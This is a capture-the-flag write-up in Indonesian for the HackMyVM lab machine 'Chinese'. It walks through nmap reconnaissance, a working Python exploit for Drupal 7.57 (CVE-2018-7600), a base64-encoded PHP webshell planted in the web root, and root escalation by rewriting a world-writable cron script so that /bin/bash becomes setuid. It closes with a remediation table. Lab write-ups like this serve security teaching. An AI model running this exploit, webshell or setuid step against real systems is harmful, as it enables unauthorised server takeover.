# Chinese Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | Chinese |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 6.7p1, `80/tcp` Apache 2.4.10 + Drupal 7.57, `111/tcp` rpcbind, `55913/tcp` rpc.statd |
| Kerentanan | CVE-2018-7600 (Drupalgeddon2), CWE-732 skrip yang bisa ditulis siapa saja dan dijalankan cron root |
| Tanggal | 2026-12-01 |

Mesin ini terhubung bridged ke Wi-Fi yang sama dengan Kali, jadi IP-nya didapat dari DHCP router dan bisa berubah setiap boot. Web root menjalankan Drupal 7.57, yang rentan terhadap Drupalgeddon2, jadi dua request HTTP sudah cukup untuk menjalankan perintah sebagai `www-data`. Di folder web juga ada hint yang mengarah ke brute force login dan upload module, tetapi CVE-nya membuat langkah itu tidak perlu. Dari sana, `/opt/task.sh` bisa ditulis siapa saja dan root menjalankannya setiap menit lewat cron, jadi satu baris di file itu membuat `/bin/bash` setuid dan kedua flag terbuka.

Langkah web-nya adalah CVE-2018-7600. Langkah root-nya tidak punya CVE, itu CWE-732: skrip yang bisa ditulis user lokal mana pun dan dijalankan cron root setiap menit.

```mermaid
flowchart LR
    A["Wi-Fi 2<br/>192.168.1.5/24"] -->|"nmap /24 -p22"| B["192.168.1.7<br/>Drupal 7.57"]
    B -->|"seed user_pass<br/>lalu render name/#value"| C["www-data<br/>webshell.php"]
    C -->|"task.sh bisa ditulis<br/>cron jalan sebagai root"| D["/bin/bash setuid"]
    D --> E["root"]
```

## 1. Menemukan IP

Mesin ini terhubung bridged ke Wi-Fi yang sama dengan Kali, jadi IP-nya didapat dari DHCP router dan bisa berubah setiap boot. Alamatnya tidak ditampilkan di konsol mesin, dan mesin menolak ICMP, jadi ping tidak memberi jawaban. Cara yang dipakai di sini adalah memindai seluruh subnet pada port 22 dari Kali.

Karena mesin menolak ICMP, `-Pn` dipakai supaya hasilnya tidak bergantung pada probe discovery. `-n` mencegah reverse DNS, dan `--open` membuat nmap hanya mencetak host yang port 22-nya terbuka:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -n -p22 --open 192.168.1.0/24
```

Blok yang cocok berisi baris `Nmap scan report for 192.168.1.7` dan baris port yang menunjukkan `22/tcp open`. Setelah IP-nya ketemu, langkah 2 memindai seluruh port di alamat itu.

`--open` sudah menyaring host yang port 22-nya tertutup. Kalau tetap ingin memakai `grep`, pola `22/tcp open` cukup diberi konteks dua atau tiga baris (`-B 2` atau `-B 3`), bukan lima, karena konteks lima baris bisa ikut menarik baris penutup host sebelumnya.

## 2. Nmap

Mesin ini menolak ICMP, jadi `-Pn` dipakai supaya scan tidak bergantung pada probe discovery. Tanpa `-Pn`, nmap masih bisa menemukan host lewat probe TCP ke port 80 dan 443, tetapi hasilnya bergantung pada port yang kebetulan terbuka. Scan SYN penuh dari Kali:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sS -p- -T4 --min-rate 4000 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:00 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0030s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
55913/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 13.97 seconds
```

Port `55913` belum punya nama service sampai nmap bertanya ke portmapper. Deteksi versi pada keempat port:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sT -sC -sV -p 22,80,111,55913 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:03 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0011s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey:
|   1024 64:cb:cb:c4:71:64:07:91:29:a7:81:da:00:ca:cd:7d (DSA)
|   2048 99:20:30:59:a7:03:9e:fa:9d:12:bb:39:64:54:0a:0b (RSA)
|   256 6a:c9:ba:44:fc:d2:d5:b0:27:bf:f8:71:3b:23:2a:38 (ECDSA)
|_  256 cb:2c:93:2b:30:d2:03:25:f0:6b:84:c2:de:12:8d:09 (ED25519)
80/tcp    open  http    Apache httpd 2.4.10 ((Debian))
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
|_/LICENSE.txt /MAINTAINERS.txt
|_http-title: Welcome to 192.168.226.134 | 192.168.226.134
|_http-server-header: Apache/2.4.10 (Debian)
|_http-generator: Drupal 7 (http://drupal.org)
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          33801/udp   status
|   100024  1          47180/tcp6  status
|   100024  1          49627/udp6  status
|_  100024  1          55913/tcp   status
55913/tcp open  status  1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done at 2026-12-01 09:03 +0700; 1 IP address (1 host up) scanned in 16.82 seconds
```

Ada empat hal yang menonjol:

- `OpenSSH 6.7p1` dengan `deb8u4` menunjukkan Debian 8 di atas Apache 2.4.10, jadi mesinnya sudah tua dan exploit web berbasis versi cukup masuk akal.
- Port 80 menjalankan Drupal 7, dan `robots.txt` menyebutkan titik masuk standarnya (`CHANGELOG.txt`, `install.php`, `cron.php`).
- Port `55913` adalah `rpc.statd` (RPC #100024), terbuka karena `rpcbind` mendengarkan di sana. Port-nya dinamis dan hanya ketahuan lewat `rpcinfo`.
- Judul halamannya masih `192.168.226.134`, alamat tempat image ini dibangun. Perbedaan itu berasal dari mesinnya sendiri, bukan redirect.

Port 80 menyajikan situs Drupal:

<img src="chinese-web.png" alt="Situs Drupal di port 80 pada 192.168.1.7" width="100%">

## 3. Drupal 7.57 jadi RCE

`/CHANGELOG.txt` menyebutkan versi persisnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.7/CHANGELOG.txt | head

Drupal 7.57, 2018-02-21
-----------------------
- Fixed security issues (multiple vulnerabilities). See SA-CORE-2018-001.

Drupal 7.56, 2017-06-21
-----------------------
- Fixed security issues (access bypass). See SA-CORE-2017-003.

Drupal 7.55, 2017-06-07
```

<img src="changelog.png" alt="Drupal 7.57 di CHANGELOG.txt" width="100%">

Patch CVE-2018-7600 baru masuk di 7.58, jadi 7.57 adalah rilis 7.x terakhir yang rentan. Selisih versi itulah yang menjadi rencananya: versinya sendiri sudah cukup, dan form API 7.x membutuhkan dua request, bukan satu.

Request yang sering diambil dari PoC publik (`element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`) adalah jalur Drupal 8. Kalau request itu ditembak ke mesin ini, hasilnya hanya form register:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -X POST "http://192.168.1.7/?q=user/register&element_parents=account%2Fmail%2F%23value&ajax_form=1&_wrapper_format=drupal_ajax" \
  --data "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id" -o /dev/null -w "%{http_code} %{size_download}\n"
200 8466
```

Dua angka itu berasal dari `-w`: HTTP 200 dan 8466 byte HTML, tanpa output perintah.

Drupal 7 membutuhkan dua request. Request pertama menyuntikkan render array yang membawa `#post_render` ke form `user_pass`. Request kedua meminta endpoint AJAX file untuk me-render subtree `name/#value`, dan callback-nya berjalan.

Runner kecil ini melakukan dua langkah tersebut tanpa exploit-db atau Metasploit:

```python
#!/usr/bin/env python3
import re, html, sys, urllib.parse, urllib.request

B = "http://192.168.1.7"

def send(u, d=None):
    r = urllib.request.Request(u, data=urllib.parse.urlencode(d).encode() if d else None)
    with urllib.request.urlopen(r, timeout=20) as x:
        return x.read().decode("utf-8", "ignore")

def run(cmd):
    q = urllib.parse.quote(cmd, safe="")
    page = send(B + "/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru"
                   "&name%5B%23markup%5D=" + q + "&name%5B%23type%5D=markup",
                {"form_id": "user_pass", "_triggering_element_name": "name"})
    bid = re.search(r'name="form_build_id" value="([^"]+)"', page).group(1)
    res = html.unescape(send(B + "/?q=file/ajax/name/%23value/" + bid,
                             {"form_build_id": bid}))
    print(re.sub(r"<[^>]+>", "", res.split('[{"command"')[0]))

run(" ".join(sys.argv[1:]))
```

Simpan sebagai `d7.py`, buat bisa dieksekusi, lalu jalankan:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nano d7.py
# tempel kode di atas, lalu Ctrl+O, Enter, Ctrl+X

┌──(nothspec㉿Nothspec)-[~]
└─$ chmod +x d7.py
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "id; hostname; uname -r"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
3.16.0-6-amd64
```

Form id-nya berubah setiap kali dijalankan, makanya runner membaca ulang dari response pertama, bukan hardcode.

---

## 4. Shell sebagai www-data

Satu perintah per request cukup untuk enumerasi, tetapi webshell lebih nyaman. Base64 menjaga tag PHP dari shell dan URL encoder:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "echo PD9waHAKaWYoaXNzZXQoJF9HRVRbJ2NtZCddKSl7CiAgICBlY2hvICI8cHJlPiI7CiAgICBzeXN0ZW0oJF9HRVRbJ2NtZCddKTsKICAgIGVjaG8gIjwvcHJlPiI7Cn0KPz4= | base64 -d > /var/www/html/webshell.php; ls -l /var/www/html/webshell.php"
-rw-r--r-- 1 www-data www-data 98 Dec  1 12:33 /var/www/html/webshell.php
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=id; hostname"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
```

Semua balasan dibungkus `<pre>`, jadi mulai dari sini pembungkusnya tidak saya tulis lagi.

Folder web juga menyimpan hint bawaan mesinnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/html/hint.txt"

[Clue]
1. Try brute-force the Drupal login page.
2. Administrator can install modules via archive upload.
3. Once you gain web access, look for path to root.
```

<img src="hint-web.png" alt="hint.txt di web root berisi jalur yang dimaksud" width="100%">

Itu jalur yang dimaksud pembuatnya: brute force login, install module dari archive, lalu dapat eksekusi PHP. CVE-nya mencapai shell `www-data` yang sama hanya dengan dua request, jadi langkah login tidak pernah terjadi.

<img src="login-web.png" alt="Halaman login Drupal yang dimaksud hint" width="100%">

Flag user ada di sebelah web root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---
```

---

## 5. Root lewat cron dan skrip yang bisa ditulis

Dengan shell `www-data`, pertanyaan berikutnya adalah apa yang root biarkan bisa ditulis dan apa yang root jalankan sesuai jadwal, jadi yang pertama dicek adalah `/opt` dan tabel cron:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -la /opt; grep task /etc/crontab"
total 12
drwxr-xr-x  2 root root 4096 Sep 13 08:04 .
drwxr-xr-x 30 root root 4096 Oct 29 21:02 ..
-rwxrwxrwx  1 root root   12 Sep 13 10:44 task.sh
* * * * * root /opt/task.sh
```

`task.sh` dimiliki root tetapi bisa ditulis siapa saja, dan cron menjalankannya setiap menit sebagai root. Isi aslinya hanya shebang:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /opt/task.sh"
#!/bin/bash
```

Reverse shell memang bisa, tetapi mesin ini tidak membutuhkannya. Cukup buat `/bin/bash` menjadi setuid:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=printf '#!/bin/bash\nchmod +s /bin/bash\n' > /opt/task.sh; ls -l /opt/task.sh"
-rwxrwxrwx 1 root root 31 Dec  1 10:44 /opt/task.sh
```

Tunggu cron berjalan di menit berikutnya, lalu cek:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -l /bin/bash"
-rwsr-sr-x 1 root root 1029624 Nov  6  2016 /bin/bash
```

`bash -p` mempertahankan privilege setuid, jadi shell-nya berjalan sebagai root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'id; hostname'"
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
chinese
```

---

## 6. Flag

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'cat /root/root.txt'"
--- Objective Secured ---
```

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/var/www/user.txt` | bisa dibaca sebagai `www-data`, jadi webshell sudah mendapatkannya sebelum privesc |
| Root | `/root/root.txt` | hanya root yang bisa membacanya, jadi butuh shell setuid |

---

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Core Drupal tertinggal di 7.57 | CVE-2018-7600 memberi eksekusi kode tanpa login | Update ke rilis 7.x terakhir atau pindah dari Drupal 7 |
| 2 | `/opt/task.sh` bisa ditulis siapa saja dan cron root menjalankannya | User lokal mana pun menjadi root | `chmod 755`, biarkan milik root, dan jangan taruh skrip cron di path yang bisa ditulis |
| 3 | `hint.txt` di web root menyebutkan jalur serangan yang dimaksud | Mengarahkan penyerang ke brute force login dan upload module | Jangan simpan catatan di docroot |
| 4 | `rpcbind` dan `rpc.statd` terbuka di 111 dan 55913 | Tambahan permukaan pre-auth yang tidak perlu ada di web server | Matikan `rpcbind` atau tutup port-nya |
| 5 | Basis Debian 8 dengan OpenSSH 6.7p1 | End of life, tidak ada update keamanan | Upgrade OS |

Jadi ada dua kesalahan yang menentukan mesin ini bisa diambil alih: Drupal tua yang bisa diakses siapa saja, dan skrip cron root yang bisa ditulis siapa saja.
